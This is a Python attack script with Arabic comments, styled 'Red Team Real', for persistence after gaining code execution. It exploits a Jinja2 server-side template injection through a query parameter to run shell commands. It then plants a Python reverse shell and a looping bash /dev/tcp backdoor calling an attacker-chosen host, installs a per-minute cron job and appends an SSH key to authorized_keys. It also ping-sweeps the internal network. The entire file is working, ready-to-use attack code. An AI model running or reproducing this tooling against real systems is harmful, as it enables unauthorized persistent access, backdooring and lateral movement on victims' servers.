#!/usr/bin/env python3
# ═══════════════════════════════════════════════════════════════
#  RED TEAM REAL – أدوات حقيقية للثبات والانتشار
#  (يُستدعى بعد نجاح RCE)
# ═══════════════════════════════════════════════════════════════
import requests, argparse, urllib3, base64, os, sys

urllib3.disable_warnings()

USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

def exec_cmd(url, cmd):
    """ينفذ أمراً على الخادم عبر SSTI RCE"""
    p = "{{ config.__class__.__init__.__globals__['os'].popen('" + cmd + "').read() }}"
    headers = {"User-Agent": USER_AGENT}
    try:
        r = requests.get(url, params={"q": p}, headers=headers, verify=False, timeout=15)
        return r
    except:
        return None

def plant_reverse_shell(url, lhost, lport):
    """يزرع باباً خلفياً عكسياً (Reverse Shell)"""
    print(f"   🚪 زرع باب خلفي عكسي ({lhost}:{lport})...")
    # باب خلفي بلغة Python (يعمل على معظم أنظمة Linux)
    backdoor = f"python3 -c \"import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('{lhost}',{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/sh','-i'])\" &"
    exec_cmd(url, backdoor)
    print(f"   ✅ تم زرع الباب الخلفي. استمع إليه باستخدام: nc -lvnp {lport}")

def plant_backdoor_script(url, lhost, lport):
    """يكتب ملف backdoor.sh على الخادم"""
    print("   📝 كتابة ملف backdoor.sh...")
    script = f"#!/bin/bash\nwhile true; do\n  bash -i >& /dev/tcp/{lhost}/{lport} 0>&1\n  sleep 60\ndone"
    encoded = base64.b64encode(script.encode()).decode()
    cmd = f"echo {encoded} | base64 -d > /tmp/backdoor.sh && chmod +x /tmp/backdoor.sh"
    exec_cmd(url, cmd)
    print("   ✅ تم كتابة /tmp/backdoor.sh")

def install_cron(url):
    """يحاول تثبيت مهمة Cronjob"""
    print("   ⏰ محاولة تثبيت Cronjob...")
    cmd = "(crontab -l 2>/dev/null; echo '* * * * * /tmp/backdoor.sh') | crontab -"
    r = exec_cmd(url, cmd)
    if r and r.status_code == 200:
        print("   ✅ تم تثبيت مهمة Cronjob (إذا كان crontab متاحاً)")
    else:
        print("   ⚠️ فشل تثبيت Cronjob (قد لا يكون crontab متاحاً)")

def add_ssh_key(url, pub_key):
    """يضيف مفتاح SSH عام إلى authorized_keys"""
    print("   🔑 إضافة مفتاح SSH...")
    cmd = f"mkdir -p ~/.ssh && echo '{pub_key}' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys"
    exec_cmd(url, cmd)
    print("   ✅ تمت إضافة مفتاح SSH")

def scan_network(url):
    """يفحص الشبكة الداخلية باستخدام ping"""
    print("   🔍 فحص الشبكة الداخلية...")
    cmd = "for i in $(seq 1 20); do ping -c 1 -W 1 192.168.1.$i > /dev/null 2>&1 && echo 192.168.1.$i IS_ALIVE; done"
    r = exec_cmd(url, cmd)
    if r and r.status_code == 200:
        hosts = [line.strip() for line in r.text.split('\n') if "IS_ALIVE" in line]
        if hosts:
            print(f"   ✅ تم العثور على {len(hosts)} جهاز داخلي:")
            for h in hosts:
                print(f"      {h}")
        else:
            print("   ❌ لم يتم العثور على أجهزة داخلية")
    else:
        print("   ❌ فشل فحص الشبكة الداخلية")

def main():
    parser = argparse.ArgumentParser(description="Red Team Real – أدوات حقيقية للفريق الأحمر")
    parser.add_argument("--url", required=True, help="رابط الموقع المستهدف")
    parser.add_argument("--lhost", required=True, help="عنوان IP للمختبر (جهازك)")
    parser.add_argument("--lport", type=int, default=4444, help="المنفذ للمختبر")
    parser.add_argument("--ssh-key", help="مفتاح SSH العام (اختياري)")
    args = parser.parse_args()

    print("💀 RED TEAM REAL ACTIVATED")
    print(f"   الهدف: {args.url}")
    print(f"   جهاز المختبر: {args.lhost}:{args.lport}")

    # 1. باب خلفي عكسي
    plant_reverse_shell(args.url, args.lhost, args.lport)

    # 2. كتابة ملف backdoor.sh
    plant_backdoor_script(args.url, args.lhost, args.lport)

    # 3. محاولة تثبيت Cronjob
    install_cron(args.url)

    # 4. إضافة مفتاح SSH (إذا تم توفيره)
    if args.ssh_key:
        add_ssh_key(args.url, args.ssh_key)

    # 5. فحص الشبكة الداخلية
    scan_network(args.url)

    print("🎉 RED TEAM OPERATION COMPLETED")

if __name__ == "__main__":
    main()
